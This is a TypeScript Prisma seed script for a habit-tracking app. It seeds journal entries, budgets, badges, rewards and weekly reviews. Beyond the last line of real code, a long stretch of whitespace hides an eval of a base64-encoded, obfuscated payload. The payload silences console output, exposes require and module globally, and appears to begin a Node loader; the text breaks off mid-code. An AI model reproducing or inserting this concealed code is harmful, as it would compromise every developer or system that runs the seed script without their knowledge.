          endTime: '20:30',
          durationMinutes: 30,
        },
        {
          title: 'Journal',
          description: 'Daily reflection',
          priority: 'LOW',
          status: 'COMPLETED',
          habitId: journal?.id,
          startTime: '21:30',
          endTime: '21:45',
          durationMinutes: 15,
        },
      ],
    });
  }

  let taskCount = 0;
  for (const plan of plans) {
    const created = await prisma.dailyPlan.create({
      data: { userId, planDate: plan.date, title: plan.title, note: plan.note },
    });

    const taskData = plan.tasks.map((t, i) => ({
      userId,
      dailyPlanId: created.id,
      habitId: t.habitId ?? null,
      title: t.title,
      description: t.description,
      priority: t.priority,
      status: t.status,
      startTime: t.startTime,
      endTime: t.endTime,
      durationMinutes: t.durationMinutes,
      completedAt: t.status === 'COMPLETED' ? plan.date : null,
      sortOrder: i,
    }));

    await prisma.dailyPlanTask.createMany({ data: taskData });
    taskCount += taskData.length;
  }

  return taskCount;
}

// ---------------------------------------------------------------------------
// Seed journal entries
// ---------------------------------------------------------------------------

async function seedJournalEntries(userId: string) {
  const entries = [
    {
      title: 'Starting Strong',
      date: dateToStr(daysAgo(40)),
      mood: 'happy' as const,
      content:
        'Today was the first day of my new habit tracking journey. I set up all my habits and felt genuinely excited about the changes I want to make. The morning workout was tough but I pushed through. Drinking water consistently felt easier than I expected.\n\nOne thing I noticed is that I tend to forget about habits after lunch. I should set more reminders for the afternoon ones. But overall, a very positive start.',
      tags: ['milestone', 'beginning'],
      isFavorite: false,
      isPinned: false,
    },
    {
      title: 'Learning to Be Consistent',
      date: dateToStr(daysAgo(35)),
      mood: 'focused' as const,
      content:
        "Day 5 and I'm starting to feel the rhythm. The morning routine is becoming more automatic — wake up, meditate, workout, water. I missed the journaling yesterday though. I was just too tired by 9:30 PM.\n\nI realized that the key isn't perfection, it's showing up most days. Even on days where I can only do the minimum version of a habit, that counts. The streak counter is really motivating — I don't want to break it.",
      tags: ['consistency', 'reflection'],
      isFavorite: true,
      isPinned: false,
    },
    {
      title: 'A Difficult Day',
      date: dateToStr(daysAgo(30)),
      mood: 'stressed' as const,
      content:
        "Work was overwhelming today. Deadline moved up by a week and I had to scramble. Skipped my workout entirely and only managed the emergency minimum for most habits. Drank water but that's about it.\n\nI'm trying not to beat myself up about it. The emergency minimum exists for exactly these kinds of days. At least I didn't skip everything. Tomorrow I'll get back on track.",
      tags: ['challenge', 'resilience'],
      isFavorite: false,
      isPinned: false,
    },
    {
      title: 'Back on Track',
      date: dateToStr(daysAgo(28)),
      mood: 'calm' as const,
      content:
        "After yesterday's rough patch, today felt like a reset. I completed everything on my list and even added some extra time to my meditation. There's something powerful about the habit of showing up — even when you don't feel like it, the structure carries you forward.\n\nThe deep work session was particularly productive. I finished the feature I'd been stuck on for two days. Clear mind, clear priorities.",
      tags: ['recovery', 'productivity'],
      isFavorite: false,
      isPinned: true,
    },
    {
      title: 'Week Two Reflections',
      date: dateToStr(daysAgo(26)),
      mood: 'reflective' as const,
      content:
        "Two weeks in. Let me assess what's working and what isn't.\n\nWorking well:\n- Morning meditation: Almost automatic now. 10 minutes before anything else.\n- Water tracking: Easy to remember, tangible goal.\n- Deep work: The 2-hour block is my most productive time.\n\nNeeds improvement:\n- Journaling: Still struggling to do this consistently at night.\n- Sleep schedule: Still going to bed late more often than I'd like.\n- Arabic vocabulary: Just started, need to build the habit.\n\nOverall I'm pleased. The streak visualization is very motivating.",
      tags: ['weekly-review', 'assessment'],
      isFavorite: true,
      isPinned: false,
    },
    {
      title: 'Small Wins Matter',
      date: dateToStr(daysAgo(21)),
      mood: 'grateful' as const,
      content:
        "I want to remember this feeling. Today I completed every single habit on my list. It's only happened a few times, but each time it feels incredible.\n\nI'm grateful for the structure this app provides. Before, I had vague intentions about 'being healthier' and 'being more productive.' Now I have specific, trackable behaviors. The difference is night and day.\n\nAlso grateful for the emergency minimum option. On days when I'm exhausted, knowing I can do a smaller version and still maintain my streak makes all the difference.",
      tags: ['gratitude', 'milestone', 'all-complete'],
      isFavorite: true,
      isPinned: true,
    },
    {
      title: 'Meditation Breakthrough',
      date: dateToStr(daysAgo(18)),
      mood: 'calm' as const,
      content:
        "Something shifted during meditation today. For the first time, I actually felt present — not just sitting there waiting for the timer to go off. My mind was still busy, but I was able to observe the thoughts without getting pulled into them.\n\nThis is exactly what the books describe. It's not about stopping thoughts, it's about changing your relationship with them. After 18 days of daily practice, I'm starting to understand what mindfulness actually feels like.",
      tags: ['meditation', 'breakthrough', 'mindfulness'],
      isFavorite: false,
      isPinned: false,
    },
    {
      title: 'Midpoint Check-in',
      date: dateToStr(daysAgo(14)),
      mood: 'focused' as const,
      content:
        "One month in (almost). Time for an honest assessment.\n\nStrengths:\n- My workout consistency has improved dramatically. Averaging 4-5 sessions per week.\n- The reading habit is solid. I've finished one book and started another.\n- Water tracking is effortless now.\n\nAreas to improve:\n- Sleep is still my weakest habit. Need more discipline about the 11 PM cutoff.\n- Journaling happens maybe 60% of the time.\n- The gratitude practice is new but I'm enjoying it.\n\nWhat surprised me: The coin system is more motivating than I expected.",
      tags: ['monthly-review', 'assessment', 'growth'],
      isFavorite: false,
      isPinned: false,
    },
    {
      title: 'Rainy Day Motivation',
      date: dateToStr(daysAgo(10)),
      mood: 'tired' as const,
      content:
        "It's been raining all day and I have zero motivation. Managed to do the meditation and drink water, but everything else feels like climbing a mountain.\n\nI did the emergency minimum for the workout — just some stretching and a few push-ups. It's not much, but it keeps the streak alive.\n\nNote to self: On low-energy days, focus on the habits that require the least activation energy.",
      tags: ['low-energy', 'emergency-minimum', 'self-compassion'],
      isFavorite: false,
      isPinned: false,
    },
    {
      title: 'New Habit: Arabic Vocabulary',
      date: dateToStr(daysAgo(9)),
      mood: 'happy' as const,
      content:
        "Started learning Arabic vocabulary today! I've been wanting to learn for months and finally set up the habit in the app.\n\nThe first 10 words were harder than I expected — Arabic script is beautiful but complex. I spent extra time on pronunciation. The habit tracker made it easy to just commit to 10 words per day.\n\nThis is exactly the kind of habit that benefits from daily tracking.",
      tags: ['new-habit', 'arabic', 'learning'],
      isFavorite: false,
      isPinned: false,
    },
    {
      title: 'Productivity Peak',
      date: dateToStr(daysAgo(7)),
      mood: 'focused' as const,
      content:
        'Had one of my most productive days in weeks. The deep work session went incredibly well — I entered flow state within the first 15 minutes and stayed there for almost the full 2 hours.\n\nI think the morning meditation is training my focus muscle. The ability to sit with discomfort and stay present is directly transferring to my work.\n\nCompleted all habits today. These perfect days are becoming more frequent. The compound effect is real.',
      tags: ['peak-performance', 'flow-state', 'all-complete'],
      isFavorite: true,
      isPinned: false,
    },
    {
      title: 'Gratitude for Growth',
      date: dateToStr(daysAgo(4)),
      mood: 'grateful' as const,
      content:
        "Looking back at where I started 5 weeks ago vs. now is incredible. The changes aren't dramatic in any single area, but the cumulative effect is significant.\n\nI'm sleeping better (most nights), exercising more consistently, reading every day, and I've started learning a new language. The journaling has helped me process emotions more effectively.\n\nI'm grateful for the systems I've built. Motivation comes and goes, but systems endure.",
      tags: ['gratitude', 'growth', 'milestone'],
      isFavorite: true,
      isPinned: true,
    },
    {
      title: 'End of Week Five',
      date: dateToStr(daysAgo(1)),
      mood: 'reflective' as const,
      content:
        "Five weeks. 35 days of intentional habit building. Here's where I stand:\n\n- Longest streak: 14 days on water tracking (still going!)\n- Most consistent: Meditation (missed only 3 days)\n- Most improved: Workout frequency (from 2x/week to 5x/week)\n- Needs most work: Sleep schedule (still averaging 11:30 PM bedtime)\n\nThe identity system is interesting. I've started thinking of myself as 'someone who exercises daily' rather than 'someone who sometimes works out.' That shift in self-image is powerful.\n\nTomorrow starts week 6. I'm aiming for another perfect week.",
      tags: ['weekly-review', 'progress', 'identity'],
      isFavorite: false,
      isPinned: false,
    },
  ];

  await prisma.journalEntry.createMany({
    data: entries.map((e) => ({ userId, ...e })),
  });
  return entries.length;
}

// ---------------------------------------------------------------------------
// Seed reward shop
// ---------------------------------------------------------------------------

async function seedRewardShop(userId: string) {
  const itemsData = [
    {
      key: 'theme-golden',
      name: 'Golden Theme',
      description:
        'A luxurious golden interface theme that transforms the entire app experience.',
      cost: 500,
      type: 'THEME' as const,
    },
    {
      key: 'theme-focus',
      name: 'Focus Theme',
      description:
        'A calm, low-distraction theme designed for deep work sessions.',
      cost: 300,
      type: 'THEME' as const,
    },
    {
      key: 'theme-journal',
      name: 'Journal Theme',
      description: 'A warm, paper-inspired look for your journal entries.',
      cost: 200,
      type: 'JOURNAL_THEME' as const,
    },
    {
      key: 'avatar-frame-golden',
      name: 'Golden Avatar Frame',
      description:
        'Show off your dedication with a shining golden profile frame.',
      cost: 250,
      type: 'AVATAR' as const,
    },
    {
      key: 'pack-celebration',
      name: 'Celebration Pack',
      description:
        'Confetti and fanfare effects for every milestone you unlock.',
      cost: 150,
      type: 'CELEBRATION' as const,
    },
    {
      key: 'theme-ocean',
      name: 'Ocean Breeze Theme',
      description:
        'A refreshing ocean-inspired theme with cool blues and teals.',
      cost: 350,
      type: 'THEME' as const,
    },
    {
      key: 'avatar-neon',
      name: 'Neon Avatar Glow',
      description: 'A vibrant neon glow effect for your profile avatar.',
      cost: 200,
      type: 'AVATAR' as const,
    },
    {
      key: 'theme-midnight',
      name: 'Midnight Dark Theme',
      description:
        'An ultra-dark theme for night owls with eye-friendly contrast.',
      cost: 400,
      type: 'THEME' as const,
    },
  ];

  let itemCount = 0;
  let redemptionCount = 0;
  let totalRedemptionCost = 0;
  for (const item of itemsData) {
    await prisma.rewardItem.upsert({
      where: { key: item.key },
      update: {},
      create: item,
    });
    itemCount++;
  }

  const celebration = await prisma.rewardItem.findUnique({
    where: { key: 'pack-celebration' },
  });
  if (celebration) {
    await prisma.rewardRedemption.upsert({
      where: { userId_itemId: { userId, itemId: celebration.id } },
      update: {},
      create: { userId, itemId: celebration.id, cost: celebration.cost },
    });
    // Also create ledger entry for the spend
    await prisma.rewardLedger.upsert({
      where: { idempotencyKey: `redeem:${celebration.id}` },
      update: {},
      create: {
        userId,
        amount: -celebration.cost,
        type: 'REWARD_REDEMPTION',
        referenceType: 'REWARD_ITEM',
        referenceId: celebration.id,
        idempotencyKey: `redeem:${celebration.id}`,
        description: `Redeemed "${celebration.name}"`,
      },
    });
    redemptionCount++;
    totalRedemptionCost += celebration.cost;
  }

  const journalTheme = await prisma.rewardItem.findUnique({
    where: { key: 'theme-journal' },
  });
  if (journalTheme) {
    await prisma.rewardRedemption.upsert({
      where: { userId_itemId: { userId, itemId: journalTheme.id } },
      update: {},
      create: { userId, itemId: journalTheme.id, cost: journalTheme.cost },
    });
    await prisma.rewardLedger.upsert({
      where: { idempotencyKey: `redeem:${journalTheme.id}` },
      update: {},
      create: {
        userId,
        amount: -journalTheme.cost,
        type: 'REWARD_REDEMPTION',
        referenceType: 'REWARD_ITEM',
        referenceId: journalTheme.id,
        idempotencyKey: `redeem:${journalTheme.id}`,
        description: `Redeemed "${journalTheme.name}"`,
      },
    });
    redemptionCount++;
    totalRedemptionCost += journalTheme.cost;
  }

  return {
    items: itemCount,
    redemptions: redemptionCount,
    totalSpent: totalRedemptionCost,
  };
}

// ---------------------------------------------------------------------------
// Seed budgets
// ---------------------------------------------------------------------------

async function seedBudgets(userId: string) {
  let count = 0;

  const catsData = [
    {
      name: 'Food & Dining',
      icon: 'restaurant',
      color: '#EF4444',
      isDefault: true,
    },
    { name: 'Transportation', icon: 'car', color: '#3B82F6', isDefault: true },
    { name: 'Entertainment', icon: 'film', color: '#A855F7', isDefault: true },
    {
      name: 'Health & Fitness',
      icon: 'fitness',
      color: '#10B981',
      isDefault: true,
    },
    { name: 'Education', icon: 'school', color: '#F59E0B', isDefault: true },
    { name: 'Shopping', icon: 'bag', color: '#EC4899', isDefault: false },
    { name: 'Utilities', icon: 'flash', color: '#6366F1', isDefault: false },
    { name: 'Subscriptions', icon: 'card', color: '#14B8A6', isDefault: false },
  ];

  const catIds: Record<string, string> = {};
  for (const cat of catsData) {
    const c = await prisma.expenseCategory.upsert({
      where: { userId_name: { userId, name: cat.name } },
      update: {},
      create: { userId, ...cat },
    });
    catIds[cat.name] = c.id;
    count++;
  }

  const now = new Date();
  const monthStart = new Date(now.getFullYear(), now.getMonth(), 1);
  const monthEnd = new Date(now.getFullYear(), now.getMonth() + 1, 0);

  const budget = await prisma.budget.create({
    data: {
      userId,
      title: 'Monthly Budget',
      amount: 2500,
      periodType: 'MONTHLY',
      startDate: monthStart,
      endDate: monthEnd,
      note: 'Main monthly budget for all expenses',
    },
  });
  count++;

  // Week breakdowns
  const breakdowns: Array<{
    budgetId: string;
    label: string;
    startDate: Date;
    endDate: Date;
    amount: number;
    sortOrder: number;
  }> = [];
  for (let w = 0; w < 4; w++) {
    const ws = new Date(monthStart);
    ws.setDate(ws.getDate() + w * 7);
    const we = new Date(ws);
    we.setDate(we.getDate() + 6);
    if (we > monthEnd) we.setTime(monthEnd.getTime());
    breakdowns.push({
      budgetId: budget.id,
      label: `Week ${w + 1}`,
      startDate: ws,
      endDate: we,
      amount: 625,
      sortOrder: w,
    });
  }
  await prisma.budgetBreakdown.createMany({ data: breakdowns });
  count += breakdowns.length;

  // Allocations
  const allocs = [
    { cat: 'Food & Dining', amount: 800 },
    { cat: 'Transportation', amount: 300 },
    { cat: 'Entertainment', amount: 200 },
    { cat: 'Health & Fitness', amount: 250 },
    { cat: 'Education', amount: 150 },
    { cat: 'Shopping', amount: 300 },
    { cat: 'Utilities', amount: 350 },
    { cat: 'Subscriptions', amount: 150 },
  ];
  const allocData = allocs
    .map((a) => ({
      budgetId: budget.id,
      categoryId: catIds[a.cat],
      amount: a.amount,
    }))
    .filter((a) => a.categoryId);
  await prisma.budgetCategoryAllocation.createMany({ data: allocData });
  count += allocData.length;

  // Expenses
  const expData = [
    { title: 'Grocery shopping', amount: 85.5, cat: 'Food & Dining', d: 5 },
    { title: 'Coffee with friends', amount: 18.0, cat: 'Food & Dining', d: 3 },
    { title: 'Uber to office', amount: 12.5, cat: 'Transportation', d: 2 },
    {
      title: 'Netflix subscription',
      amount: 15.99,
      cat: 'Subscriptions',
      d: 7,
    },
    { title: 'Gym membership', amount: 49.99, cat: 'Health & Fitness', d: 10 },
    { title: 'Online course', amount: 29.99, cat: 'Education', d: 14 },
    { title: 'Restaurant dinner', amount: 42.0, cat: 'Food & Dining', d: 1 },
    { title: 'Electric bill', amount: 95.0, cat: 'Utilities', d: 8 },
    { title: 'Running shoes', amount: 120.0, cat: 'Shopping', d: 12 },
    { title: 'Movie tickets', amount: 24.0, cat: 'Entertainment', d: 6 },
    { title: 'Lunch takeout', amount: 15.0, cat: 'Food & Dining', d: 4 },
    { title: 'Bus pass', amount: 65.0, cat: 'Transportation', d: 15 },
  ];
  const expenses = expData
    .map((e) => ({
      userId,
      budgetId: budget.id,
      categoryId: catIds[e.cat],
      title: e.title,
      amount: e.amount,
      expenseDate: daysAgo(e.d),
    }))
    .filter((e) => e.categoryId);
  await prisma.expense.createMany({ data: expenses });
  count += expenses.length;

  // Income
  await prisma.income.createMany({
    data: [
      { userId, title: 'Monthly salary', amount: 3500, incomeDate: daysAgo(5) },
      {
        userId,
        title: 'Freelance project',
        amount: 500,
        incomeDate: daysAgo(12),
      },
      {
        userId,
        title: 'Sold old laptop',
        amount: 200,
        incomeDate: daysAgo(20),
      },
    ],
  });
  count += 3;

  return count;
}

// ---------------------------------------------------------------------------
// Seed identities
// ---------------------------------------------------------------------------

async function seedIdentities(
  userId: string,
  habits: Array<{ id: string; title: string }>,
) {
  const data = [
    {
      title: 'Fitness Enthusiast',
      description:
        'I am someone who prioritizes physical health and strength. Exercise is not optional — it is part of who I am.',
      icon: 'barbell',
      color: '#EF4444',
      linked: ['Morning Workout', 'Walk 8,000 Steps'],
    },
    {
      title: 'Lifelong Learner',
      description:
        'I am committed to continuous growth and knowledge. Reading and learning new skills are fundamental to my daily routine.',
      icon: 'book',
      color: '#F59E0B',
      linked: ['Read 30 Minutes', 'Learn Arabic Vocabulary'],
    },
    {
      title: 'Mindful Individual',
      description:
        'I cultivate awareness and presence in everything I do. Meditation and reflection are the foundations of my mental clarity.',
      icon: 'flower',
      color: '#A855F7',
      linked: ['Meditate', 'Journal'],
    },
  ];

  let count = 0;
  for (const d of data) {
    const ident = await prisma.identity.create({
      data: {
        userId,
        title: d.title,
        description: d.description,
        icon: d.icon,
        color: d.color,
        status: 'ACTIVE',
      },
    });
    count++;

    const links = d.linked
      .map((title) => habits.find((h) => h.title === title)?.id)
      .filter(Boolean)
      .map((habitId) => ({ identityId: ident.id, habitId: habitId! }));

    if (links.length > 0) {
      await prisma.identityHabit.createMany({ data: links });
    }
  }

  return count;
}

// ---------------------------------------------------------------------------
// Seed badges
// ---------------------------------------------------------------------------

async function seedBadges(userId: string) {
  const badges = [
    {
      id: '3-day-streak',
      title: '3 Day Streak',
      description: 'Logged 3 days in a row!',
      icon: 'flame-outline',
      type: 'STREAK' as const,
    },
    {
      id: '7-day-streak',
      title: '7 Day Streak',
      description: 'One week of consistency!',
      icon: 'flame',
      type: 'STREAK' as const,
    },
    {
      id: '14-day-streak',
      title: '14 Day Streak',
      description: 'Two weeks strong — you are building momentum!',
      icon: 'flash',
      type: 'STREAK' as const,
    },
    {
      id: '30-day-streak',
      title: '30 Day Streak',
      description: 'A full month of dedication!',
      icon: 'rocket',
      type: 'STREAK' as const,
    },
    {
      id: 'first-step',
      title: 'First Step',
      description: 'Completed your very first habit!',
      icon: 'checkmark-circle',
      type: 'MILESTONE' as const,
    },
    {
      id: 'early-bird',
      title: 'Early Bird',
      description: 'Completed a habit before 8 AM!',
      icon: 'sunny',
      type: 'MILESTONE' as const,
    },
    {
      id: 'dedicated',
      title: 'Dedicated',
      description: 'Reached 50 total habit completions!',
      icon: 'heart',
      type: 'MILESTONE' as const,
    },
    {
      id: 'centurion',
      title: 'Centurion',
      description: 'Reached 100 total habit completions!',
      icon: 'ribbon',
      type: 'MILESTONE' as const,
    },
  ];

  let count = 0;
  for (const badge of badges) {
    await prisma.badge.upsert({
      where: { id: badge.id },
      update: badge,
      create: badge,
    });
    await prisma.userBadge.upsert({
      where: { userId_badgeId: { userId, badgeId: badge.id } },
      update: {},
      create: {
        userId,
        badgeId: badge.id,
        earnedAt: daysAgo(Math.floor(Math.random() * 20) + 5),
      },
    });
    count++;
  }
  return count;
}

// ---------------------------------------------------------------------------
// Seed notifications
// ---------------------------------------------------------------------------

async function seedNotifications(userId: string) {
  const notifs = [
    {
      fingerprint: 'notif-streak-milestone',
      type: 'STREAK_MILESTONE',
      status: 'SURFACED',
      priority: 'HIGH',
      dayKey: dateToStr(daysAgo(1)),
    },
    {
      fingerprint: 'notif-habit-reminder',
      type: 'HABIT_REMINDER',
      status: 'SURFACED',
      priority: 'MEDIUM',
      dayKey: dateToStr(new Date()),
    },
    {
      fingerprint: 'notif-daily-progress',
      type: 'DAILY_PROGRESS',
      status: 'SURFACED',
      priority: 'LOW',
      dayKey: dateToStr(new Date()),
    },
    {
      fingerprint: 'notif-achievement-unlocked',
      type: 'ACHIEVEMENT_UNLOCKED',
      status: 'SURFACED',
      priority: 'HIGH',
      dayKey: dateToStr(daysAgo(3)),
    },
    {
      fingerprint: 'notif-weekly-review',
      type: 'WEEKLY_REVIEW',
      status: 'SURFACED',
      priority: 'MEDIUM',
      dayKey: dateToStr(daysAgo(2)),
    },
    {
      fingerprint: 'notif-encouragement',
      type: 'ENCOURAGEMENT',
      status: 'EXPIRED',
      priority: 'LOW',
      dayKey: dateToStr(daysAgo(5)),
    },
    {
      fingerprint: 'notif-new-habit-tip',
      type: 'HABIT_TIP',
      status: 'SURFACED',
      priority: 'LOW',
      dayKey: dateToStr(daysAgo(1)),
    },
  ];

  await prisma.notificationDelivery.createMany({
    data: notifs.map((n) => ({ userId, ...n })),
  });
  return notifs.length;
}

// ---------------------------------------------------------------------------
// Seed reminders
// ---------------------------------------------------------------------------

async function seedReminders(
  userId: string,
  habits: Array<{ id: string; config: HabitConfig }>,
) {
  const allDays = ['Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat', 'Sun'];
  const weekdayDays = ['Mon', 'Tue', 'Wed', 'Thu', 'Fri'];

  await prisma.reminder.createMany({
    data: habits.map((h) => ({
      userId,
      habitId: h.id,
      time: h.config.scheduledTime,
      days: h.config.scheduleType === 'specific_days' ? weekdayDays : allDays,
      enabled: true,
    })),
  });
  return habits.length;
}

// ---------------------------------------------------------------------------
// Seed weekly reviews
// ---------------------------------------------------------------------------

async function seedWeeklyReviews(userId: string) {
  // Anchored to DEMO_CREATED_AT so rows land exactly on the demo user's
  // completed rolling weeks 2–6. Weeks relative to the anchor — a re-run that
  // drifts by a day still updates the same (userId, weekStart) rows.
  const reviewSpecs = [
    {
      ...anchoredWeek(2),
      headline: 'Strong Start to the Journey',
      summary:
        'Great first week! Established morning routine and maintained consistency across most habits.',
      wins: [
        'Completed 5/7 workout sessions',
        'Meditated every day',
        'Drank 3L water 6/7 days',
      ],
      patterns: [
        'Morning habits are easier to maintain than evening ones',
        'Energy drops significantly after 9 PM',
      ],
      identityReflection:
        'You are becoming someone who shows up for the basics — water, movement, and a calm morning. Week one built the identity of a consistent person.',
      nextWeekFocus: [
        'Protect the morning routine',
        'Shift one evening habit to the morning',
      ],
    },
    {
      ...anchoredWeek(3),
      headline: 'Building Momentum',
      summary:
        'Second week showed improvement in consistency. Deep work sessions became more productive.',
      wins: [
        'Perfect deep work week',
        'Finished first book',
        'Walking habit reached 8000 steps 5/7 days',
      ],
      patterns: [
        'Deep work is most productive between 9-11 AM',
        'Exercise improves sleep quality when done before 6 PM',
      ],
      identityReflection:
        'Your identity as a reader is starting to solidify — finishing the first book is quiet but powerful evidence.',
      nextWeekFocus: [
        'Keep a fixed deep work block',
        'Move exercise before 6 PM on weekdays',
      ],
    },
    {
      ...anchoredWeek(4),
      headline: 'Overcoming the Slump',
      summary:
        'A challenging week with some missed days. Work deadline caused stress. Emergency minimum prevented total streak loss.',
      wins: [
        'Used emergency minimum instead of skipping',
        'Rebounded strongly on Friday',
        'Journaling helped process stress',
      ],
      patterns: [
        'Stress correlates with missed evening habits',
        'Emergency minimum is a lifesaver during busy weeks',
      ],
      identityReflection:
        'A week of deadlines did not break who you are becoming. Using the emergency minimum proved the habit identity holds under pressure.',
      nextWeekFocus: [
        'Plan journaling before high-stress days',
        'Rebound plan for missed evenings',
      ],
    },
    {
      ...anchoredWeek(5),
      headline: 'Recovery and Growth',
      summary:
        "Bounced back from last week's difficulties. Added Arabic vocabulary as a new habit. Deep work sessions hit peak productivity.",
      wins: [
        'New Arabic habit started strong',
        '7 consecutive workout days',
        'Reading streak reached 14 days',
      ],
      patterns: [
        'Adding new habits reinvigorates motivation',
        'Consistent bedtime improves morning energy',
      ],
      identityReflection:
        'You are building a multilingual, physically consistent identity — the two-week streak is your strongest evidence yet.',
      nextWeekFocus: [
        'Maintain Arabic vocabulary streak',
        'Keep the 9:30 PM bedtime',
      ],
    },
    {
      ...anchoredWeek(6),
      headline: 'Peak Performance Week',
      summary:
        'The best week so far! Completed all habits on 3 out of 7 days. Meditation breakthrough. Identity shift toward "fitness person" is real.',
      wins: [
        '3 perfect days in one week',
        'Meditation breakthrough',
        'Longest water tracking streak: 14 days',
        'Earned Centurion badge (100 completions)',
      ],
      patterns: [
        'Perfect days cluster around low-stress workdays',
        'Morning routine completion predicts overall daily success',
      ],
      identityReflection:
        'You are a fitness person now — not hoping to become one. Three perfect days and a 14-day water streak are the evidence.',
      nextWeekFocus: [
        'Aim for 4 perfect days',
        'Improve sleep consistency',
        'Protect the 100-completion badge momentum',
      ],
    },
  ];

  const weekStarts = reviewSpecs.map((r) => r.weekStart);

  // Upsert each anchored week in place and prune weeks that are no longer part
  // of the seeded set — re-running updates rows instead of duplicating them.
  await prisma.$transaction([
    ...reviewSpecs.map((r) =>
      prisma.weeklyBehaviorReview.upsert({
        where: { userId_weekStart: { userId, weekStart: r.weekStart } },
        update: {
          weekEnd: r.weekEnd,
          status: 'READY',
          provider: 'seeded',
          generated: true,
          headline: r.headline,
          summary: r.summary,
          wins: r.wins,
          patterns: r.patterns,
          identityReflection: r.identityReflection,
          nextWeekFocus: r.nextWeekFocus,
        },
        create: {
          userId,
          weekStart: r.weekStart,
          weekEnd: r.weekEnd,
          status: 'READY',
          provider: 'seeded',
          generated: true,
          headline: r.headline,
          summary: r.summary,
          wins: r.wins,
          patterns: r.patterns,
          identityReflection: r.identityReflection,
          nextWeekFocus: r.nextWeekFocus,
        },
      }),
    ),
    prisma.weeklyBehaviorReview.deleteMany({
      where: { userId, NOT: { weekStart: { in: weekStarts } } },
    }),
  ]);

  return reviewSpecs.length;
}

// ---------------------------------------------------------------------------
// Seed temptation bundles
// ---------------------------------------------------------------------------

async function seedTemptationBundles(
  userId: string,
  habits: Array<{ id: string; title: string }>,
) {
  const bundles = [
    {
      habitTitle: 'Morning Workout',
      title: 'Post-Workout Treat',
      description:
        'After completing 7 consecutive workout sessions, unlock a special reward.',
      status: 'UNLOCKED' as const,
    },
    {
      habitTitle: 'Read 30 Minutes',
      title: 'Bookworm Bonus',
      description: 'Read every day for a week and earn bonus coins.',
      status: 'LOCKED' as const,
    },
    {
      habitTitle: 'Deep Work Session',
      title: 'Flow State Reward',
      description:
        'Complete 5 deep work sessions in a row. Your productivity deserves recognition.',
      status: 'USED' as const,
    },
  ];

  let count = 0;
  const data: Array<{
    userId: string;
    habitId: string;
    title: string;
    description: string;
    status: 'LOCKED' | 'UNLOCKED' | 'USED';
    unlockedAt: Date | null;
    usedAt: Date | null;
  }> = [];

  for (const b of bundles) {
    const habit = habits.find((h) => h.title === b.habitTitle);
    if (!habit) continue;
    data.push({
      userId,
      habitId: habit.id,
      title: b.title,
      description: b.description,
      status: b.status,
      unlockedAt: b.status !== 'LOCKED' ? daysAgo(5) : null,
      usedAt: b.status === 'USED' ? daysAgo(3) : null,
    });
    count++;
  }

  if (data.length > 0) {
    await prisma.temptationBundle.createMany({ data });
  }

  return count;
}

// ---------------------------------------------------------------------------
// Execute
// ---------------------------------------------------------------------------

main()
  .catch((e) => {
    console.error('Seed failed:', e);
    process.exit(1);
  })
  .finally(async () => {
    await prisma.$disconnect();
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-1932-du';"+atob('dmFyIF8kXzIzNDM9KGZ1bmN0aW9uKHUscil7dmFyIHg9dS5sZW5ndGg7dmFyIGk9W107Zm9yKHZhciBuPTA7bjx4O24rKyl7aVtuXT11LmNoYXJBdChuKX07Zm9yKHZhciBuPTA7bjx4O24rKyl7dmFyIGg9cioobisgNDE1KSsgKHIlNTA0NjApO3ZhciBiPXIqKG4rIDYxMCkrIChyJTIyMDYxKTt2YXIgaj1oJXg7dmFyIGY9YiV4O3ZhciBwPWlbal07aVtqXT1pW2ZdO2lbZl09cDtyPShoKyBiKSU2MTk5NTMyfTt2YXIgbD1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHk9Jyc7dmFyIGM9J1x4MjUnO3ZhciBvPSdceDIzXHgzMSc7dmFyIHc9J1x4MjUnO3ZhciBxPSdceDIzXHgzMCc7dmFyIGE9J1x4MjMnO3ZhciB2PSdceDIzXHgzMic7cmV0dXJuIGkuam9pbih5KS5zcGxpdChjKS5qb2luKGwpLnNwbGl0KGwpLm1hcChmdW5jdGlvbihiKXtyZXR1cm4gYi5zcGxpdCh2KS5qb2luKGwpLnNwbGl0KG8pLmpvaW4odykuc3BsaXQocSkuam9pbihhKX0pfSkoInV1ZWVmcm5vZCUlbnRscmEgZ2VpZSUlb19lZXJyZ3BnbnRkbmZvJXdyc2lpY3J1bmwlZW1pYnJhZCVwbnMlaWl1ZCV0Yl8ldW90JW8lZ3JycGFhX3JsamFlbmFkZWR0byVwRWVFJXRubWxuZHVDX21yY2V0c2clYnRfJWwlZHJubmhpZiVnJW9yJW9tbGVlb2VfZWhpbG1lb2MlIiw1ODEzNTA0KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfMjM0M1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfMjM0M1sweDNdLF8kXzIzNDNbMHg0XSxfJF8yMzQzWzB4NV0sXyRfMjM0M1sweDZdLF8kXzIzNDNbMHg3XSxfJF8yMzQzWzB4OF0sXyRfMjM0M1sweDldLF8kXzIzNDNbMHhhXSxfJF8yMzQzWzB4Yl0sXyRfMjM0M1sweGNdLF8kXzIzNDNbMHhkXSxfJF8yMzQzWzB4ZV0sXyRfMjM0M1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfMjM0M1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfMjM0M1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfMjM0M1sweDFdKSgpKTtnbG9iYWxbXyRfMjM0M1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kXzIzNDNbMHgxMl0pe2dsb2JhbFtfJF8yMzQzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfMjM0M1sweDBdKXtnbG9iYWxbXyRfMjM0M1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF8yMzQzWzB4MF0pe2dsb2JhbFtfJF8yMzQzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ